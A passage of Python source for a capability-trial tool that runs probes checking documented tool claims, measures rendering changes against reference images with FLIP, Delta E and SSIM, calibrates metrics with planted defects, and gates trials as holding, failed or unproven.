        "stl": head.startswith(b"solid") or len(data) >= 84, "step": head.startswith(b"ISO-10303-21"),
        "obj": bool(re.search(rb"(^|\n)v\s", data[:4096])), "ply": data.startswith(b"ply"),
        "3mf": data.startswith(b"PK\x03\x04"), "pdf": data.startswith(b"%PDF"),
        "mp4": data[4:8] == b"ftyp", "svg": b"<svg" in data[:4096],
    }.get(kind, False)


def unmet_needs(needs: dict, python: str, which: Callable = shutil.which,
                run: Callable = subprocess.run) -> Optional[str]:
    """Why this probe cannot be attempted here, or None."""
    here = _os_name()
    if needs.get("os") and here not in needs["os"]:
        return f"needs {'/'.join(needs['os'])}, this is {here}"
    gpu = needs.get("gpu", "none")
    has_nvidia = which("nvidia-smi") is not None
    has_apple = here == "macos" and platform.machine().lower() in ("arm64", "aarch64")
    if (gpu == "nvidia" and not has_nvidia) or (gpu == "apple" and not has_apple) or \
            (gpu == "any" and not (has_nvidia or has_apple)):
        return f"needs a {gpu} GPU, none found here"
    for name in needs.get("env", []):
        if not os.environ.get(name):
            return f"needs the environment variable {name}"
    for c in needs.get("cmd", []):
        if which(c) is None:
            return f"not installed: {c}"
    for raw in needs.get("path", []):
        if not Path(os.path.expanduser(raw)).exists():
            return f"not installed: {raw}"
    for mod in needs.get("py", []):
        # Presence, not health: a module that is installed but broken must reach the probe and fail there.
        try:
            ok = run([python, "-c", "import importlib.util,sys\ntry:\n    s=importlib.util.find_spec(sys.argv[1])\n"
                      "except Exception:\n    s=None\nsys.exit(0 if s else 1)", mod],
                     capture_output=True, timeout=120).returncode == 0
        except (OSError, subprocess.SubprocessError):
            ok = False
        if not ok:
            return f"not installed: python module {mod}"
    for pkg in needs.get("node", []):
        npx = which("npx")  # on Windows this is npx.cmd, which cannot be started by its bare name
        if npx is None:
            return "not installed: npx"
        try:
            ok = run([npx, "--no-install", pkg, "--version"], capture_output=True, timeout=120).returncode == 0
        except (OSError, subprocess.SubprocessError):
            ok = False
        if not ok:
            return f"not installed: npm package {pkg}"
    return None


def probe_sha(claim: dict) -> str:
    """Identity of a claim's check: the command, its inputs and what it expects. A recorded result
    counts only for the check that produced it, so a probe or an expectation edited after the run
    (to make a failure go away, or by honest correction) starts from no evidence."""
    probe = claim.get("probe") or {}
    body = {"run": probe.get("run"), "env": probe.get("env") or {}, "stdin": probe.get("stdin") or "",
            "expect": claim.get("expect") or {}}
    return _sha_bytes(json.dumps(body, sort_keys=True).encode("utf-8"))[:16]


def _decode(data: bytes) -> str:
    """Text of a stream: UTF-16 when it says so, UTF-8 otherwise; Windows line ends made plain."""
    if len(data) > 2 * OUT_KEEP:
        data = data[:OUT_KEEP] + b"\n" + data[-OUT_KEEP:]
    if data[:2] in (b"\xff\xfe", b"\xfe\xff"):
        text = data.decode("utf-16", "replace")
    else:
        text = data.decode("utf-8", "replace")
    return text.replace("\r\n", "\n")


def absent_reason(code: int, err: str) -> Optional[str]:
    """'not installed: …' when the process ended because the tool is not here, else None."""
    if code in ABSENT_EXITS:
        return f"not installed: {ABSENT_EXITS[code]}"
    last = next((ln.strip() for ln in reversed(err.splitlines()) if ln.strip()), "")
    if code != 0:
        for rx, what in ABSENT_LAST_LINE:
            m = rx.search(last)
            if m:
                return ("not installed: " + what.format(Path(m.group(1)).name if m.groups() else ""))[:200]
    return None


def unreachable_host(argv: list[str]) -> Optional[str]:
    """The first web host named in argv, when it cannot be reached from here; else None.
    Uses the system's proxy settings. Any HTTP answer, or a TLS complaint, means the network is up."""
    import urllib.error
    import urllib.request
    m = next((re.search(r"https?://[^/\s'\"]+", a) for a in argv if re.search(r"https?://", a)), None)
    if not m:
        return None
    origin = m.group(0)
    try:
        req = urllib.request.Request(origin, method="HEAD", headers={"User-Agent": "capability-trial/1"})
        urllib.request.urlopen(req, timeout=8).close()  # noqa: S310 - http(s) only, by the regex above
    except urllib.error.HTTPError:
        return None
    except urllib.error.URLError as exc:
        return None if "ssl" in type(exc.reason).__name__.lower() or "CERTIFICATE" in str(exc.reason) else origin
    except (OSError, ValueError):
        return origin
    return None


def _kill_tree(proc: subprocess.Popen) -> None:
    """Stop the probe and everything it started."""
    try:
        if os.name == "nt":
            subprocess.run(["taskkill", "/T", "/F", "/PID", str(proc.pid)], capture_output=True, timeout=20)
        else:
            os.killpg(proc.pid, signal.SIGKILL)
    except (OSError, subprocess.SubprocessError):
        pass
    try:
        proc.kill()
    except OSError:
        pass


def run_argv(argv: list[str], cwd: Path, env: dict, stdin: str, timeout_s: int, scratch: Path) -> tuple[int, str, str]:
    """Run one command with no shell, in its own process group, output to files (so a helper that
    keeps a pipe open cannot hang the read). Raises FileNotFoundError or subprocess.TimeoutExpired."""
    exe = shutil.which(argv[0], path=env.get("PATH")) or argv[0]  # npx is npx.cmd on Windows
    kw: dict = {"start_new_session": True} if os.name != "nt" else \
        {"creationflags": getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0)}
    with open(scratch / "stdout", "wb") as fo, open(scratch / "stderr", "wb") as fe:
        proc = subprocess.Popen([exe, *argv[1:]], cwd=str(cwd), env=env, stdout=fo, stderr=fe,
                                stdin=subprocess.PIPE if stdin else subprocess.DEVNULL, **kw)
        try:
            if stdin:
                try:
                    proc.stdin.write(stdin.encode("utf-8"))
                    proc.stdin.close()
                except OSError:
                    pass
            code = proc.wait(timeout=timeout_s)
        except subprocess.TimeoutExpired:
            _kill_tree(proc)
            proc.wait(timeout=20)
            raise
        finally:
            if proc.poll() is not None:
                _kill_tree(proc)  # nothing a probe started outlives it
    return code, _decode((scratch / "stdout").read_bytes()), _decode((scratch / "stderr").read_bytes())


def run_probe(claim: dict, python: str = sys.executable) -> dict:
    """Run one documented claim's probe. Returns {result, reason?, measured?, probe_sha}."""
    probe, expect = claim["probe"], claim["expect"]
    psha = probe_sha(claim)
    needs = probe.get("needs", {})
    why = unmet_needs(needs, python)
    if why:
        return {"result": "skipped", "reason": why, "probe_sha": psha}
    with tempfile.TemporaryDirectory(prefix="captrial-", ignore_cleanup_errors=True) as td:
        tmp = Path(td) / "work"
        tmp.mkdir()
        posix = (lambda v: v.replace("\\", "/")) if os.name == "nt" else (lambda v: v)  # '\U' breaks inline code
        subs = {k: posix(v) for k, v in {"tmp": str(tmp), "python": python, **make_fixtures(tmp)}.items()}
        argv = [_fill(a, subs) for a in probe["run"]]
        env = {**os.environ, **{k: _fill(v, subs) for k, v in probe.get("env", {}).items()}}
        t0 = _now()
        try:
            code, out, err = run_argv(argv, tmp, env, probe.get("stdin") or "", probe["timeout_s"], Path(td))
        except FileNotFoundError:
            return {"result": "skipped", "reason": f"not installed: {argv[0]}", "probe_sha": psha}
        except subprocess.TimeoutExpired:
            return {"result": "error", "reason": f"timed out after {probe['timeout_s']} s", "probe_sha": psha}
        except OSError as exc:
            return {"result": "error", "reason": f"could not run: {exc.__class__.__name__}", "probe_sha": psha}
        gone = absent_reason(code, err)
        if gone:  # checked before the exit code: an absent tool must not satisfy "exits 1 on a bad file"
            return {"result": "skipped", "reason": gone, "probe_sha": psha}
        measured: dict = {"exit": code, "seconds": round((_now() - t0).total_seconds(), 1)}
        misses = []
        want_exit = expect.get("exit", 0)
        if code != want_exit:
            if _argv0(argv[0]) == "curl" and code in CURL_NET_EXITS:
                return {"result": "error", "reason": f"network: curl exit {code}", "probe_sha": psha}
            misses.append(f"exit {code}, expected {want_exit}")
        for key, text in (("stdout_re", out), ("stderr_re", err)):
            if key in expect:
                m = re.search(expect[key], text, re.M)
                measured[key] = bool(m)
                if not m:
                    misses.append(f"{key} did not match")
        f = expect.get("file")
        if f:
            p = tmp / f["path"]
            size = p.stat().st_size if p.is_file() else -1
            measured["file_bytes"] = size
            if size < max(1, f.get("min_bytes", 1)):
                misses.append(f"{f['path']} missing or under {f.get('min_bytes', 1)} bytes")
            elif "magic" in f:
                measured["magic"] = magic_ok(p.read_bytes()[:8192], f["magic"])
                if not measured["magic"]:
                    misses.append(f"{f['path']} is not {f['magic']}")
        if misses and needs.get("net"):
            host = unreachable_host(probe["run"])
            if host:  # the documentation was never tested: the network was not there
                return {"result": "error", "reason": f"network: could not reach {host}"[:200], "probe_sha": psha}
    if misses:
        return {"result": "fail", "reason": "; ".join(misses)[:200], "measured": measured, "probe_sha": psha}
    return {"result": "pass", "measured": measured, "probe_sha": psha}


# ------------------------------------------------------------------------------ measurement

def northstar_ids(project: Path) -> tuple[set, str]:
    """Row ids named in the first cell of any table row in NORTHSTAR.md, and the file's hash."""
    p = project / "NORTHSTAR.md"
    if not p.is_file():
        raise ValueError(f"{p} not found: a measurement must cite a northstar row")
    text = p.read_text(encoding="utf-8")
    ids = set()
    for line in text.splitlines():
        if not line.lstrip().startswith("|"):
            continue
        cells = line.strip().strip("|").split("|")
        first = cells[0].strip() if cells else ""
        ids.update(re.findall(r"`([A-Za-z0-9][A-Za-z0-9_.-]*)`", first))
        if re.fullmatch(r"[A-Za-z]{1,4}-?\d{1,3}", first):
            ids.add(first)
    return ids, _sha_bytes(text.encode("utf-8"))


def vqa_compare(root: Path, reference: Path, builds: list[Path]) -> list[dict]:
    """Distances of each build to the reference, in input order, from `vqa compare`."""
    with tempfile.TemporaryDirectory(prefix="captrial-vqa-") as td:
        res = subprocess.run([sys.executable, str(root / VQA_REL), "compare", str(reference),
                              *[str(b) for b in builds], "--output", td],
                             capture_output=True, text=True, timeout=1800)
        rank = Path(td) / "compare_rank.json"
        if res.returncode != 0 or not rank.is_file():
            raise RuntimeError("vqa compare failed: " + (res.stderr or res.stdout).strip().splitlines()[-1:][0][:160]
                               if (res.stderr or res.stdout).strip() else "vqa compare failed")
        detail = json.loads(rank.read_text(encoding="utf-8"))["detail"]
    if len(detail) != len(builds):
        raise RuntimeError("vqa compare returned a different number of results than builds")
    out = []
    for d in detail:
        if d.get("warning"):
            raise ValueError(f"not a same-pose pair: {d['warning'][:120]}")
        out.append({"flip_mean": float(d["flip"]["mean"]), "flip_p95": float(d["flip"]["p95"]),
                    "delta_e_mean": float(d["delta_e"]["mean"]), "delta_e_p95": float(d["delta_e"]["p95"]),
                    "ssim": float(d["ssim"]), "backend": str(d["flip"]["backend"])})
    return out


def _frames(p: Path) -> list[Path]:
    return sorted(f for f in p.iterdir() if f.suffix.lower() in (".png", ".jpg", ".jpeg"))


def _sample(n: int, limit: int) -> list[int]:
    if n <= limit:
        return list(range(n))
    return sorted({round(i * (n - 1) / (limit - 1)) for i in range(limit)})


def measure_arms(root: Path, reference: Path, arms: list[Path], max_frames: int,
                 compare: Callable = vqa_compare) -> tuple[list[dict], str, str, Optional[dict]]:
    """Measure every arm against the reference. Stills: one compare. Clips: frame by frame,
    matched by sorted order, averaged per arm. Returns (values per arm, backend, medium, frames)."""
    if reference.is_dir():
        if not all(a.is_dir() for a in arms):
            raise ValueError("a clip reference needs every capture to be a folder of frames")
        ref_frames = _frames(reference)
        arm_frames = [_frames(a) for a in arms]
        if not ref_frames or any(len(f) != len(ref_frames) for f in arm_frames):
            raise ValueError("every clip must have the same number of frames as the reference clip")
        idx = _sample(len(ref_frames), max_frames)
        sums = [dict.fromkeys(METRICS, 0.0) for _ in arms]
        worst = [0.0 for _ in arms]
        backend = ""
        for i in idx:
            vals = compare(root, ref_frames[i], [f[i] for f in arm_frames])
            for k, v in enumerate(vals):
                backend = backend or v["backend"]
                if v["backend"] != backend:
                    raise ValueError("FLIP backend changed between frames")
                for m in METRICS:
                    sums[k][m] += v[m]
                worst[k] = max(worst[k], v["flip_mean"])
        values = [{m: round(s[m] / len(idx), 6) for m in METRICS} | {"flip_worst_frame": round(worst[k], 6)}
                  for k, s in enumerate(sums)]
        return values, backend, "clip", {"used": len(idx), "total": len(ref_frames)}
    if any(a.is_dir() for a in arms):
        raise ValueError("a still reference needs every capture to be an image file")
    vals = compare(root, reference, arms)
    backends = {v["backend"] for v in vals}
    if len(backends) != 1:
        raise ValueError("FLIP backend differs between captures; two formulas never compare")
    return [{m: round(v[m], 6) for m in METRICS} for v in vals], backends.pop(), "still", None


def _hash_arm(p: Path) -> str:
    if p.is_dir():
        return _sha_bytes("".join(_sha_file(f) for f in _frames(p)).encode("ascii"))
    return _sha_file(p)


def judge(metric: str, baseline: list[float], candidate: list[float], bar: dict) -> dict:
    """Movement of one metric: the gain must beat the baseline's own spread and a minimum effect."""
    lower = METRICS[metric]
    b_mean = sum(baseline) / len(baseline)
    c_mean = sum(candidate) / len(candidate)
    noise = max(baseline) - min(baseline)
    threshold = max(bar["noise_k"] * noise, bar["min_effect_rel"] * abs(b_mean))
    delta = (b_mean - c_mean) if lower else (c_mean - b_mean)
    movement = "improved" if delta > threshold else "regressed" if delta < -threshold else "flat"
    return {"movement": movement, "delta": round(delta, 6), "noise": round(noise, 6),
            "threshold": round(threshold, 6), "baseline_mean": round(b_mean, 6), "candidate_mean": round(c_mean, 6)}


def previous_anchor(rows: list[dict], key: tuple) -> Optional[float]:
    """Where the last record for this measurement left the primary metric (continuity anchor)."""
    for r in reversed(rows):
        if r.get("kind") == "impact" and (r["id"], r["project"], r["northstar"], r["mode"], r["medium"],
                                          r["reference_sha"], r["backend"], r["primary"]) == key:
            arm = r["candidate"] if r["movement"] in ("improved", "rebaselined") else r["baseline"]
            vals = [x["value"][r["primary"]] for x in arm]
            return sum(vals) / len(vals)
    return None


def record_impact(root: Path, tid: str, trial: dict, bar: dict, project: Path, northstar: str, mode: str,
                  reference: Path, baseline: list[Path], candidate: list[Path], max_frames: int,
                  rows: list[dict], compare: Callable = vqa_compare, det: Optional[dict] = None) -> dict:
    if trial["role"] not in ("producer", "reference"):
        raise ValueError(f"'{tid}' is a {trial['role']}: an impact measurement is for something that changes pixels")
    if mode not in trial["serves"]:
        raise ValueError(f"'{tid}' does not claim to serve {mode} (register says {trial['serves']})")
    ids, ns_sha = northstar_ids(project)
    if northstar not in ids:
        raise ValueError(f"northstar row '{northstar}' is not in {project.name}/NORTHSTAR.md")
    if len(baseline) < bar["min_baseline_captures"]:
        raise ValueError(f"need {bar['min_baseline_captures']} or more baseline captures: one capture has no noise floor")
    for p in [reference, *baseline, *candidate]:
        if not p.exists():
            raise ValueError(f"{p} not found")
    arms = [*baseline, *candidate]
    shas = [_hash_arm(a) for a in arms]
    if set(shas[:len(baseline)]) & set(shas[len(baseline):]):
        raise ValueError("a candidate capture is byte-identical to a baseline capture")
    values, backend, medium, frames = measure_arms(root, reference, arms, max_frames, compare)
    primary = bar["primary_metric"]
    nb = len(baseline)
    b_vals, c_vals = values[:nb], values[nb:]
    verdicts = {m: judge(m, [v[m] for v in b_vals], [v[m] for v in c_vals], bar) for m in METRICS}
    j = verdicts[primary]
    row = {**_stamp("impact", tid, root, det), "project": project.name, "northstar": northstar,
           "northstar_sha": ns_sha, "mode": mode, "medium": medium, "reference_sha": _hash_arm(reference),
           "backend": backend, "primary": primary,
           "baseline": [{"sha": s, "value": v} for s, v in zip(shas[:nb], b_vals)],
           "candidate": [{"sha": s, "value": v} for s, v in zip(shas[nb:], c_vals)],
           "movement": j["movement"], "delta": j["delta"], "noise": j["noise"], "threshold": j["threshold"],
           "newly_worse": sorted(m for m, v in verdicts.items() if m != primary and v["movement"] == "regressed")}
    if frames:
        row["frames"] = frames
    if j["baseline_mean"] and j["noise"] > bar["max_baseline_noise_rel"] * abs(j["baseline_mean"]):
        raise ValueError("baseline captures disagree with each other too much to judge anything "
                         f"(spread {j['noise']} against mean {j['baseline_mean']})")
    anchor = previous_anchor(rows, (tid, row["project"], northstar, mode, medium, row["reference_sha"], backend, primary))
    if anchor is not None:
        row["anchor"] = round(anchor, 6)
        if abs(j["baseline_mean"] - anchor) > max(j["threshold"], bar["min_effect_rel"] * abs(anchor)):
            # the baseline is not where the last record left things: record the new footing, judge nothing
            row["movement"] = "rebaselined"
            row["note"] = "baseline differs from the last record; this row only resets the footing"
    return row


def record_calibration(root: Path, tid: str, trial: dict, metric_cmd: list[str], value_re: str, reference: Path,
                       benign: list[Path], planted: list[Path], lower_is_worse: bool, bar: dict,
                       runner: Callable = subprocess.run, det: Optional[dict] = None) -> dict:
    if trial["role"] != "instrument":
        raise ValueError(f"'{tid}' is a {trial['role']}: calibration is evidence for an instrument")
    if len(benign) < 2 or not planted:
        raise ValueError("calibration needs two or more benign variants (clean or noise-only), so the metric's "
                         "noise floor is measured, and one or more planted defects")
    if len({_sha_file(p) for p in benign}) < 2:
        raise ValueError("the benign variants are byte-identical: they measure no noise floor")
    errs = lint_probe({"run": metric_cmd, "timeout_s": 600}, "metric-cmd")
    if errs:
        raise ValueError(errs[0])
    if not any("{test}" in a for a in metric_cmd) or not any("{ref}" in a for a in metric_cmd):
        raise ValueError("metric-cmd must contain {ref} and {test}")
    rx = re.compile(value_re)
    if rx.groups != 1:
        raise ValueError("value-re needs exactly one capture group around the number")

    def score(test: Path) -> float:
        argv = [a.replace("{ref}", str(reference)).replace("{test}", str(test)) for a in metric_cmd]
        res = runner(argv, capture_output=True, text=True, timeout=600)
        m = rx.search((res.stdout or "") + "\n" + (res.stderr or ""))
        if not m:
            raise ValueError(f"no number matched value-re in the metric's output for {test.name}")
        return float(m.group(1))

    sign = -1.0 if lower_is_worse else 1.0
    b = [{"sha": _sha_file(p), "value": score(p)} for p in benign]
    pl = [{"sha": _sha_file(p), "value": score(p)} for p in planted]
    floor = max(sign * x["value"] for x in b)
    spread = floor - min(sign * x["value"] for x in b)
    margin = max(spread, bar["min_effect_rel"] * abs(floor))
    for x in pl:
        x["caught"] = sign * x["value"] > floor + margin
    misses = sum(1 for x in pl if not x["caught"])
    separation = min(sign * x["value"] for x in pl) - floor
    return {**_stamp("calibration", tid, root, det),
            "metric_cmd": metric_cmd, "value_re": value_re, "lower_is_worse": lower_is_worse, "reference_sha": _sha_file(reference), "benign": b, "planted": pl,
            "separation": round(separation, 6), "margin": round(margin, 6), "misses": misses,
            "result": "pass" if misses == 0 else "fail"}


def record_reference(root: Path, tid: str, trial: dict, project: Path, northstar: str, mode: str, plate: Path,
                     capture: Path, compare: Callable = vqa_compare, det: Optional[dict] = None) -> dict:
    if trial["role"] not in ("reference", "producer"):
        raise ValueError(f"'{tid}' is a {trial['role']}: a reference record is for something that supplies plates")
    ids, ns_sha = northstar_ids(project)
    if northstar not in ids:
        raise ValueError(f"northstar row '{northstar}' is not in {project.name}/NORTHSTAR.md")
    vals = compare(root, plate, [capture])[0]
    return {**_stamp("reference", tid, root, det), "project": project.name, "northstar": northstar,
            "northstar_sha": ns_sha, "mode": mode, "plate_sha": _sha_file(plate), "capture_sha": _sha_file(capture),
            "backend": vals["backend"], "distance": {m: round(vals[m], 6) for m in METRICS}}


# ------------------------------------------------------------------------------ the gate

def docs_state(trial: dict, rows: list[dict]) -> tuple[str, str]:
    """passed | failed | disputed | unproven | unprobeable, and a short count.

    A probe is a detector, and a detector that has never passed has unknown false fires: its
    failure may be a wrongly written probe as easily as a false claim. So a claim whose probe has
    only ever failed is `disputed` (someone must read the error and fix the probe or blame the
    tool), and only a probe that passed before and now passes on no device makes the trial fail."""
    probed = {c["id"]: probe_sha(c) for c in trial["claims"] if "probe" in c}
    if not probed:
        return "unprobeable", "no claim has a probe"
    latest: dict[tuple, str] = {}
    ever_passed: set = set()
    for r in rows:
        if r.get("kind") == "probe" and r["result"] in ("pass", "fail") and probed.get(r["claim"]) == r["probe_sha"]:
            latest[(r["claim"], r["device"])] = r["result"]
            if r["result"] == "pass":
                ever_passed.add(r["claim"])
    passed = broke = disputed = 0
    for c in probed:
        seen = [v for (cid, _), v in latest.items() if cid == c]
        if "pass" in seen:
            passed += 1
        elif seen and c in ever_passed:
            broke += 1
        elif seen:
            disputed += 1
    count = f"claims {passed}/{len(probed)} pass" + (f", {broke} stopped passing" if broke else "") \
            + (f", {disputed} never passed" if disputed else "")
    if broke:
        return "failed", count
    if disputed:
        return "disputed", count
    return ("passed" if passed == len(probed) else "unproven"), count


def bar_state(trial: dict, rows: list[dict]) -> tuple[str, str]:
    """met | regressed | unproven | outside, and why."""
    role = trial["role"]
    if role == "fabrication":
        return "outside", "outside the rendering bar: no visual evidence is possible"
    if role == "instrument":
        cal = [r for r in rows if r.get("kind") == "calibration"]
        if not cal:
            return "unproven", "no calibration recorded"
        # A missed defect stays missed until a later calibration catches that same file. Leaving the
        # hard case out of the next run does not clear it.
        open_misses: set = set()
        for r in cal:
            for x in r["planted"]:
                (open_misses.discard if x.get("caught") else open_misses.add)(x["sha"])
        if open_misses:
            return "regressed", f"calibration missed {len(open_misses)} planted defect(s) not caught since"
        return ("met", "calibration passed") if cal[-1]["result"] == "pass" else ("unproven", "calibration did not pass")
    if role == "reference" and any(r.get("kind") == "reference" for r in rows):
        return "met", "reference plate in use"
    latest: dict[tuple, dict] = {}
    for r in rows:
        if r.get("kind") == "impact" and r["movement"] != "rebaselined":
            latest[(r["project"], r["northstar"], r["mode"], r["medium"])] = r
    need_clip = bool(trial.get("motion"))
    good = {m for (_, _, m, med), r in latest.items() if r["movement"] == "improved" and (med == "clip" or not need_clip)}
    worse = [k for k, r in latest.items() if r["movement"] == "regressed"]
    hidden = sorted({w for r in latest.values() if r["movement"] == "improved" for w in r.get("newly_worse", [])})
    missing = [m for m in trial["serves"] if m not in good]
    if role == "reference" and not latest:
        return "unproven", "no reference plate recorded against a northstar row"
    if worse and not good:
        return "regressed", f"measured worse on {len(worse)} northstar row(s), better on none"
    if missing or worse:
        bits = ([f"no measured gain for {', '.join(missing)}" + (" (needs a clip)" if need_clip else "")] if missing else []) \
               + ([f"{len(worse)} row(s) regressed"] if worse else [])
        return "unproven", "; ".join(bits)
    return "met", "measured gain for " + ", ".join(trial["serves"]) + (f"; got worse: {', '.join(hidden)}" if hidden else "")


def evaluate(trial: dict, rows: list[dict]) -> tuple[str, int, str]:
    """(state, exit code, one line). holds 0 · failed 1 · unproven or outside 2."""
    d, dcount = docs_state(trial, rows)
    b, bwhy = bar_state(trial, rows)
    if d == "failed":
        return "failed", 1, f"failed: a documented claim that passed before now passes on no device ({dcount})"
    if b == "regressed":
        return "failed", 1, f"failed: {bwhy} ({dcount})"
    if b == "outside":
        return "outside", 2, f"outside: {bwhy} ({dcount})"
    if d == "passed" and b == "met":
        return "holds", 0, f"holds: {bwhy} ({dcount})"
    if d == "disputed":
        return "unproven", 2, f"unproven: a claim's check fails and has never passed: fix the check or blame the tool ({dcount})"
    why = bwhy if b != "met" else ("claims not all proven" if d == "unproven" else "no claim can be probed by a script")
    return "unproven", 2, f"unproven: {why} ({dcount})"


def deadlines(root: Path) -> dict[str, datetime]:
    """When each trial's window ends, from its change-ledger row."""
    out: dict[str, datetime] = {}
    p = root / CHANGE_LOG_REL
    if not p.is_file():
        return out
    for line in p.read_text(encoding="utf-8").splitlines():
        try:
            r = json.loads(line)
        except json.JSONDecodeError:
            continue
        test = r.get("test") if isinstance(r, dict) else None
        if r.get("kind") == "change" and isinstance(test, dict) and test.get("tool") == f"09-tools/{NAME}":
            args = test.get("args", [])
            start = _parse_ts(r.get("ts"))
            if args[:1] == ["gate"] and len(args) > 1 and start:
                out[args[1]] = start + timedelta(days=int(r.get("window_days", 0)))
    return out


def report(root: Path, now: Optional[datetime] = None) -> list[dict]:
    reg = load_register(root)
    rows = load_rows(root)
    ends = deadlines(root)
    now = now or _now()
    out = []
    for tid in sorted(reg["trials"]):
        t = reg["trials"][tid]
        mine = [r for r in rows if r.get("id") == tid]
        state, code, line = evaluate(t, mine)
        end = ends.get(tid)
        over = bool(end and now >= end)
        if state == "holds":
            ask = "promote" if t["status"] == "pilot" else "keep"
        elif state == "failed":
            ask = "remove"
        elif over:
            ask = "remove" if t["status"] == "pilot" else "review"
        elif "never passed" in line:
            ask = "diagnose"
        else:
            ask = "keep-trying"
        out.append({"id": tid, "status": t["status"], "role": t["role"], "state": state, "exit": code, "line": line,
                    "window_ends": _ts(end) if end else None, "days_left": (end - now).days if end else None,
                    "ask": ask, "evidence_rows": len(mine)})
    return out


# ------------------------------------------------------------------------------ commands

def _trial(root: Path, tid: str) -> tuple[dict, dict]:
    reg = load_register(root)
    if tid not in reg["trials"]:
        raise ValueError(f"'{tid}' is not in {TRIALS_REL}")
    return reg, reg["trials"][tid]


def _emit(row_or_rows, args, root: Path) -> int:
    rows = row_or_rows if isinstance(row_or_rows, list) else [row_or_rows]
    if getattr(args, "write", False):
        why = _may_write()
        if why:
            print(why, file=sys.stderr)
            return 1
        for r in rows:
            _append(root, r)
    if getattr(args, "json", False):
        print(json.dumps(rows if isinstance(row_or_rows, list) else rows[0], indent=2, sort_keys=True))
    return 0


def cmd_list(args, root: Path) -> int:
    rep = [r for r in report(root) if not args.status or r["status"] == args.status]
    if args.json:
        print(json.dumps(rep, indent=2))
        return 0
    for r in rep:
        left = "no deadline" if r["days_left"] is None else f"{r['days_left']}d left"
        print(f"{r['id']:<34} {r['status']:<8} {r['role']:<11} {r['state']:<9} {left:<12} {r['line'][:70]}")
    print(f"{len(rep)} trial(s)")
    return 0


def cmd_cap(args, root: Path) -> int:
    reg = load_register(root)
    caps = registry_caps(root) or {}
    trial = reg["trials"].get(args.id) or next(
        (t for t in reg["trials"].values() if t.get("capability") == args.id), None)
    cid = (trial or {}).get("capability") or args.id
    if trial is None and cid not in caps:
        print(f"'{args.id}' is neither a capability nor a trial", file=sys.stderr)
        return 1
    print(json.dumps({"capability": {cid: caps[cid]} if cid in caps else None, "trial": trial}, indent=2))
    return 0


def cmd_probe(args, root: Path) -> int:
    try:
        _, trial = _trial(root, args.id)
    except ValueError as exc:
        print(exc, file=sys.stderr)
        return 1
    det = _detect(root)
    rows, counts = [], dict.fromkeys(sorted(RESULTS), 0)
    for c in trial["claims"]:
        if args.claim and c["id"] != args.claim:
            continue
        if "probe" not in c:
            if not args.json:
                print(f"  manual   {c['id']}: {c['manual'][:90]}")
            continue
        res = run_probe(c, python=args.python or sys.executable)
        counts[res["result"]] += 1
        row = {**_stamp("probe", args.id, root, det), "claim": c["id"], "os": _os_name(), **res}
        rows.append(row)
        if not args.json:
            print(f"  {res['result']:<8} {c['id']}" + (f": {res['reason']}" if res.get("reason") else ""))
    if not rows:
        print("no claim with a probe matched", file=sys.stderr)
        return 2
    # A skipped probe never ran, so there is nothing measured to keep: it is printed, not recorded.
    ran = [r for r in rows if r["result"] != "skipped"]
    rc = 0
    if args.write and ran:
        why = _may_write()
        if why:
            print(why, file=sys.stderr)
            rc = 1
        else:
            for r in ran:
                _append(root, r)
    if args.json:
        print(json.dumps(rows, indent=2, sort_keys=True))
    else:
        print(f"{args.id}: " + ", ".join(f"{v} {k}" for k, v in counts.items() if v)
              + (f" ({len(ran)} recorded)" if args.write and not rc else " (not recorded; add --write)"))
        if counts["fail"]:
            print("  a failed check is a question, not yet an answer: re-run its command by hand and read the "
                  f"error. If the check is wrong, fix it in {TRIALS_REL} (that resets the claim). If the tool "
                  "is wrong, leave the failure standing.")
    return rc or (1 if counts["fail"] else 0 if counts["pass"] else 2)


def cmd_impact(args, root: Path) -> int:
    try:
        reg, trial = _trial(root, args.id)
        row = record_impact(root, args.id, trial, reg["bar"], Path(args.project).resolve(), args.northstar,
                            args.mode, Path(args.reference), [Path(p) for p in args.baseline],
                            [Path(p) for p in args.candidate], args.max_frames, load_rows(root))
    except (ValueError, RuntimeError, OSError, subprocess.SubprocessError) as exc:
        print(f"not measured: {exc}", file=sys.stderr)
        return 2
    rc = _emit(row, args, root)
    if not args.json:
        worse = f"; got worse: {', '.join(row['newly_worse'])}" if row["newly_worse"] else ""
        print(f"{args.id} · {row['northstar']} · {row['mode']} {row['medium']}: {row['movement']} "
              f"({row['primary']} moved {row['delta']}, needs more than {row['threshold']}; "
              f"baseline spread {row['noise']}; {row['backend']}){worse}"
              + ("" if args.write else " (not recorded; add --write)"))
    return rc or (1 if row["movement"] == "regressed" else 0)


def cmd_calibrate(args, root: Path) -> int:
    try:
        reg, trial = _trial(root, args.id)
        cmd = json.loads(args.metric_cmd)
        row = record_calibration(root, args.id, trial, cmd, args.value_re, Path(args.reference),
                                 [Path(p) for p in args.benign], [Path(p) for p in args.planted],
                                 args.lower_is_worse, reg["bar"])
    except (ValueError, OSError, json.JSONDecodeError, subprocess.SubprocessError) as exc:
        print(f"not calibrated: {exc}", file=sys.stderr)
        return 2
    rc = _emit(row, args, root)
    if not args.json:
        print(f"{args.id}: calibration {row['result']} — {len(row['planted']) - row['misses']} of "
              f"{len(row['planted'])} planted defect(s) clear of every benign variant "
              f"(separation {row['separation']}, margin {row['margin']})"
              + ("" if args.write else " (not recorded; add --write)"))
    return rc or (0 if row["result"] == "pass" else 1)


def cmd_reference(args, root: Path) -> int:
    try:
        _, trial = _trial(root, args.id)
        row = record_reference(root, args.id, trial, Path(args.project).resolve(), args.northstar, args.mode,
                               Path(args.plate), Path(args.capture))
    except (ValueError, RuntimeError, OSError, subprocess.SubprocessError) as exc:
        print(f"not recorded: {exc}", file=sys.stderr)
        return 2
    rc = _emit(row, args, root)
    if not args.json:
        print(f"{args.id} · {row['northstar']}: reference plate measured against a capture "
              f"(flip_mean {row['distance']['flip_mean']}, {row['backend']})"
              + ("" if args.write else " (not recorded; add --write)"))
    return rc


def cmd_gate(args, root: Path) -> int:
    try:
        _, trial = _trial(root, args.id)
    except ValueError as exc:
        print(f"unproven: {exc}")
        return 2
    _, code, line = evaluate(trial, [r for r in load_rows(root) if r.get("id") == args.id])
    print(line[:118])
    return code


def cmd_report(args, root: Path) -> int:
    rep = report(root)
    if args.json:
        print(json.dumps(rep, indent=2))
        return 0
    words = {"remove": "Propose removal (Sean decides)", "review": "Adopted but unproven (Sean decides)",
             "promote": "Proven: propose promoting to adopted", "keep": "Adopted and proven",
             "keep-trying": "Window open: evidence still needed"}
    for ask in ("remove", "review", "promote", "keep", "keep-trying"):
        group = [r for r in rep if r["ask"] == ask]
        if not group:
            continue
